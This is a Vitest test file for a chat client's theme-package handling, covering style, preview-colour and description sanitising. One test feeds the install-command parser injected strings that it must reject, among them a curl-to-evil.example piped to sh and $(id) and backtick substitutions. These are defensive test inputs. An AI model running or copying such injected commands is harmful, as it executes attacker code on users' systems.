import {expect} from "vitest";
import themes, {
	parsePreview,
	parseRecommends,
	parseStyles,
} from "../../../server/plugins/packages/themes";

describe("themes", function () {
	it("lists the built-in themes first, in order, with their names, colours and styles", function () {
		themes.loadLocalThemes();
		const all = themes.getAll();

		expect(all.slice(0, 7).map((theme) => theme.displayName)).toEqual([
			"Default",
			"Morning",
			"Horizon",
			"xseek",
			"Midnight",
			"Graphite",
			"Daylight",
		]);
		expect(all.find((theme) => theme.name === "default")).toEqual({
			displayName: "Default",
			name: "default",
			themeColor: null,
		});
		expect(all.find((theme) => theme.name === "xseek")).toEqual({
			displayName: "xseek",
			name: "xseek",
			themeColor: "#020202",
			styles: ["font", "rounded", "glow", "shadows", "layout", "ripples"],
		});
	});

	it("passes a package theme's style groups through, in a fixed order and without unknowns", function () {
		expect(parseStyles(["layout", "font", "bold", 3, "font"])).toEqual(["font", "layout"]);
		expect(parseStyles(["effects"])).toEqual(["glow", "shadows"]);
		expect(parseStyles("font")).toEqual([]);

		themes.addTheme("thelounge-theme-styled", {
			type: "theme",
			name: "Styled",
			themeColor: "#000000",
			css: "theme.css",
			styles: ["rounded", "shadows"],
		});
		expect(themes.getAll().find((theme) => theme.name === "thelounge-theme-styled")).toEqual({
			displayName: "Styled",
			name: "thelounge-theme-styled",
			themeColor: "#000000",
			styles: ["rounded", "shadows"],
		});
	});

	it("passes on that a theme wants a settings page of its own", function () {
		const manifest = {type: "theme" as const, themeColor: "#000000", css: "theme.css"};
		themes.addTheme("thelounge-theme-paged", {...manifest, settingsPage: true});
		themes.addTheme("thelounge-theme-unpaged", {...manifest, settingsPage: "yes"});
		const page = (name: string) => themes.getAll().find((t) => t.name === name)?.settingsPage;
		expect(page("thelounge-theme-paged")).toBe(true);
		expect(page("thelounge-theme-unpaged")).toBeUndefined();
	});

	it("takes a package theme's tile colours only when all four are #rrggbb", function () {
		const preview = {side: "#121214", window: "#1A1A1E", line: "#2a2a2f", accent: "#5966f3"};
		expect(parsePreview(preview)).toEqual(preview);
		expect(parsePreview({...preview, accent: "blue"})).toBeUndefined();
		expect(parsePreview({side: "#121214"})).toBeUndefined();
		expect(parsePreview([preview])).toBeUndefined();
		expect(parsePreview({...preview, extra: "#000000"})).toEqual(preview);
	});

	it("takes a recommended install command only when it names one package", function () {
		const install = (command: string) =>
			parseRecommends([{name: "pkg", install: command}])[0].install;

		for (const command of [
			"thelounge install pkg",
			"thelounge install @scope/pkg@1.2.0-rc.1",
			"thelounge install github:owner/repo#v1.2.0",
		]) {
			expect(install(command)).toBe(command);
		}

		for (const command of [
			"thelounge install pkg;curl$IFS'evil.example'|sh",
			"thelounge install $(id)",
			"thelounge install pkg&&id",
			"thelounge install github:owner/repo#`id`",
			"thelounge install --allow-server-code",
			"thelounge install pkg --allow-server-code",
		]) {
			expect(install(command), command).toBeUndefined();
		}
	});

	it("keeps control characters out of a recommendation's description", function () {
		const [rec] = parseRecommends([{name: "pkg", description: "Nice\u001b[2K\r\nicons\u202e"}]);
		expect(rec.description).toBe("Nice [2K icons");
	});

	it("keeps links in a recommendation's description", function () {
		const description = "Icons, see [the docs](https://example.com/)";
		expect(parseRecommends([{name: "pkg", description}])[0].description).toBe(description);
	});
});
